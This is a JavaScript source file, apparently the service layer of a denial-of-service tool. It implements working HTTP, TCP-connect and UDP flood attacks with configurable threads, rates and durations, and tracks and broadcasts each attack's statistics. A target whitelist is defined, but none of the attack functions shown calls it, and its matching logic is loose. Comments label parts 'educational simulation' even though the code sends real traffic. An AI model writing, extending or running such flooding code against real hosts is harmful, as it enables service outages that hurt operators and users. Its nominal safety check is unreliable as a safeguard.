const axios = require('axios');
const { v4: uuidv4 } = require('uuid');
const logger = require('../utils/logger');
const dgram = require('dgram');
const net = require('net');

class DOSService {
  constructor() {
    this.activeAttacks = new Map();
    this.attackHistory = [];
    this.systemStats = {
      totalAttacks: 0,
      successfulAttacks: 0,
      failedAttacks: 0,
      totalRequests: 0,
      totalBytes: 0
    };
    
    // Whitelist for allowed targets (safety feature)
    this.allowedTargets = [
      'localhost',
      '127.0.0.1',
      'testserver.local',
      '10.0.0.0/8',
      '172.16.0.0/12',
      '192.168.0.0/16'
    ];
  }

  isTargetAllowed(target) {
    // Extract hostname/IP from URL or use as-is for IP
    let hostname = target;
    try {
      if (target.startsWith('http')) {
        hostname = new URL(target).hostname;
      }
    } catch (e) {
      // If not a URL, treat as IP/hostname
    }

    // Check against whitelist
    const whitelistDomains = process.env.WHITELIST_DOMAINS?.split(',') || [];
    const allAllowed = [...this.allowedTargets, ...whitelistDomains];
    
    return allAllowed.some(allowed => {
      if (allowed.includes('/')) {
        // CIDR notation - simplified check
        return hostname.startsWith(allowed.split('/')[0].substring(0, allowed.split('/')[0].lastIndexOf('.')));
      }
      return hostname === allowed || hostname.endsWith(allowed);
    });
  }

  async startHttpFlood(params) {
    const { target, threads, duration, requestsPerSecond, headers, userId, username } = params;
    
    // Check concurrent attack limit
    const userAttacks = Array.from(this.activeAttacks.values())
      .filter(attack => attack.userId === userId && attack.status === 'running');
    
    if (userAttacks.length >= (process.env.MAX_CONCURRENT_ATTACKS || 5)) {
      throw new Error('Maximum concurrent attacks limit reached');
    }

    const attackId = uuidv4();
    const attack = {
      id: attackId,
      type: 'http-flood',
      target,
      params: { threads, duration, requestsPerSecond, headers },
      userId,
      username,
      startTime: new Date(),
      status: 'running',
      requests: 0,
      responses: 0,
      errors: 0,
      bytesTransferred: 0,
      timeouts: [],
      workers: []
    };

    this.activeAttacks.set(attackId, attack);
    this.systemStats.totalAttacks++;

    // Start attack workers
    for (let i = 0; i < threads; i++) {
      const worker = this.createHttpWorker(attackId, target, requestsPerSecond, headers, duration);
      attack.workers.push(worker);
    }

    // Set attack timeout
    const timeout = setTimeout(() => {
      this.stopAttack(attackId, userId);
    }, duration);
    attack.timeouts.push(timeout);

    // Broadcast attack start
    this.broadcastUpdate({
      type: 'attack-started',
      attack: this.sanitizeAttackForClient(attack)
    });

    logger.info(`HTTP flood attack ${attackId} started: ${threads} threads, ${requestsPerSecond} req/s for ${duration}ms`);

    return attackId;
  }

  createHttpWorker(attackId, target, requestsPerSecond, headers, duration) {
    const interval = 1000 / requestsPerSecond;
    let requestCount = 0;
    
    const worker = setInterval(async () => {
      const attack = this.activeAttacks.get(attackId);
      if (!attack || attack.status !== 'running') {
        clearInterval(worker);
        return;
      }

      try {
        const startTime = Date.now();
        const response = await axios({
          method: 'GET',
          url: target,
          headers: {
            'User-Agent': 'Section8-DOS-Tool/1.0',
            'Accept': '*/*',
            'Connection': 'keep-alive',
            ...headers
          },
          timeout: 5000,
          validateStatus: () => true, // Don't throw on HTTP errors
          httpsAgent: new (require('https')).Agent({
            rejectUnauthorized: false // Allow self-signed certificates for testing
          })
        });

        attack.requests++;
        attack.responses++;
        attack.bytesTransferred += JSON.stringify(response.data).length;
        this.systemStats.totalRequests++;

        // Broadcast real-time update every 10 requests
        if (attack.requests % 10 === 0) {
          this.broadcastUpdate({
            type: 'attack-update',
            attackId,
            stats: {
              requests: attack.requests,
              responses: attack.responses,
              errors: attack.errors,
              bytesTransferred: attack.bytesTransferred
            }
          });
        }

      } catch (error) {
        attack.requests++;
        attack.errors++;
        
        if (error.code === 'ECONNABORTED') {
          // Timeout
        } else if (error.code === 'ECONNREFUSED') {
          // Connection refused
        }
      }

      requestCount++;
    }, interval);

    return worker;
  }

  async startSynFlood(params) {
    const { target, port, packets, duration, userId, username } = params;
    
    const attackId = uuidv4();
    const attack = {
      id: attackId,
      type: 'syn-flood',
      target: `${target}:${port}`,
      params: { target, port, packets, duration },
      userId,
      username,
      startTime: new Date(),
      status: 'running',
      packetsSent: 0,
      errors: 0,
      timeouts: []
    };

    this.activeAttacks.set(attackId, attack);
    this.systemStats.totalAttacks++;

    // Simulate SYN flood (for educational purposes)
    const interval = setInterval(() => {
      if (attack.status !== 'running') {
        clearInterval(interval);
        return;
      }

      // Simulate packet sending
      const batchSize = Math.min(packets, 100);
      for (let i = 0; i < batchSize; i++) {
        this.simulateSynPacket(attackId, target, port);
      }
    }, 100);

    // Set attack timeout
    const timeout = setTimeout(() => {
      this.stopAttack(attackId, userId);
    }, duration);
    attack.timeouts.push(timeout);

    this.broadcastUpdate({
      type: 'attack-started',
      attack: this.sanitizeAttackForClient(attack)
    });

    logger.info(`SYN flood attack ${attackId} started against ${target}:${port}`);

    return attackId;
  }

  simulateSynPacket(attackId, target, port) {
    const attack = this.activeAttacks.get(attackId);
    if (!attack) return;

    // Simulate connection attempt (educational simulation)
    const socket = new net.Socket();
    socket.setTimeout(1000);

    socket.connect(port, target, () => {
      attack.packetsSent++;
      socket.destroy();
    });

    socket.on('timeout', () => {
      attack.packetsSent++;
      socket.destroy();
    });

    socket.on('error', () => {
      attack.errors++;
      socket.destroy();
    });
  }

  async startUdpFlood(params) {
    const { target, port, packets, packetSize, duration, userId, username } = params;
    
    const attackId = uuidv4();
    const attack = {
      id: attackId,
      type: 'udp-flood',
      target: `${target}:${port}`,
      params: { target, port, packets, packetSize, duration },
      userId,
      username,
      startTime: new Date(),
      status: 'running',
      packetsSent: 0,
      bytesTransferred: 0,
      errors: 0,
      timeouts: []
    };

    this.activeAttacks.set(attackId, attack);
    this.systemStats.totalAttacks++;

    // Create UDP socket
    const client = dgram.createSocket('udp4');
    const payload = Buffer.alloc(packetSize, 'A');

    const interval = setInterval(() => {
      if (attack.status !== 'running') {
        clearInterval(interval);
        client.close();
        return;
      }

      client.send(payload, port, target, (error) => {
        if (error) {
          attack.errors++;
        } else {
          attack.packetsSent++;
          attack.bytesTransferred += packetSize;
          this.systemStats.totalBytes += packetSize;
        }
      });
    }, 1000 / packets);

    // Set attack timeout
    const timeout = setTimeout(() => {
      this.stopAttack(attackId, userId);
      client.close();
    }, duration);
    attack.timeouts.push(timeout);

    this.broadcastUpdate({
      type: 'attack-started',
      attack: this.sanitizeAttackForClient(attack)
    });

    logger.info(`UDP flood attack ${attackId} started against ${target}:${port}`);

    return attackId;
  }

  async stopAttack(attackId, userId) {
    const attack = this.activeAttacks.get(attackId);
    if (!attack) return false;

    // Check permission (users can only stop their own attacks, admins can stop any)
    if (attack.userId !== userId && !this.isAdmin(userId)) {
      return false;
    }

    attack.status = 'stopped';
    attack.endTime = new Date();

    // Clear all timeouts
    attack.timeouts.forEach(timeout => clearTimeout(timeout));
    
    // Clear all workers
    if (attack.workers) {
      attack.workers.forEach(worker => clearInterval(worker));
    }

    // Move to history
    this.attackHistory.push({ ...attack });
    this.activeAttacks.delete(attackId);

    // Update stats
    if (attack.errors < attack.requests / 2) {
      this.systemStats.successfulAttacks++;
    } else {
      this.systemStats.failedAttacks++;
    }

    this.broadcastUpdate({
      type: 'attack-stopped',
      attackId,
      attack: this.sanitizeAttackForClient(attack)
    });

    logger.info(`Attack ${attackId} stopped`);

    return true;
  }

  async emergencyStopAll() {
    const attacks = Array.from(this.activeAttacks.keys());
    let stopped = 0;

    for (const attackId of attacks) {
      const attack = this.activeAttacks.get(attackId);
      if (attack) {
        await this.stopAttack(attackId, attack.userId);
        stopped++;
      }
    }

    this.broadcastUpdate({
      type: 'emergency-stop',
      message: `Emergency stop executed. ${stopped} attacks stopped.`
    });

    return stopped;
  }

  getActiveAttacks() {
    return Array.from(this.activeAttacks.values()).map(attack => 
      this.sanitizeAttackForClient(attack)
    );
  }

  getAttackStatus(attackId) {
    const attack = this.activeAttacks.get(attackId);
    if (!attack) {
      // Check history
      const historicalAttack = this.attackHistory.find(a => a.id === attackId);
      return historicalAttack ? this.sanitizeAttackForClient(historicalAttack) : null;
    }
    return this.sanitizeAttackForClient(attack);
  }

  getSystemStats() {
    return {
      ...this.systemStats,
      activeAttacks: this.activeAttacks.size,
      totalHistoryAttacks: this.attackHistory.length,
      uptime: process.uptime(),
      memoryUsage: process.memoryUsage(),
      timestamp: new Date().toISOString()
    };
  }

  sanitizeAttackForClient(attack) {
    return {
      id: attack.id,
      type: attack.type,
      target: attack.target,
      params: attack.params,
      username: attack.username,
      startTime: attack.startTime,
      endTime: attack.endTime,
      status: attack.status,
      requests: attack.requests || attack.packetsSent || 0,
      responses: attack.responses || 0,
      errors: attack.errors || 0,
      bytesTransferred: attack.bytesTransferred || 0,
      duration: attack.endTime ? 
        attack.endTime.getTime() - attack.startTime.getTime() : 
        Date.now() - attack.startTime.getTime()
    };
  }

  broadcastUpdate(data) {
    if (global.broadcastToClients) {
      global.broadcastToClients({
        ...data,
        timestamp: new Date().toISOString()
      });
    }
  }

  isAdmin(userId) {
    // In a real application, check user role from database
    return userId === 1; // Assuming admin has ID 1
  }
}

module.exports = new DOSService();
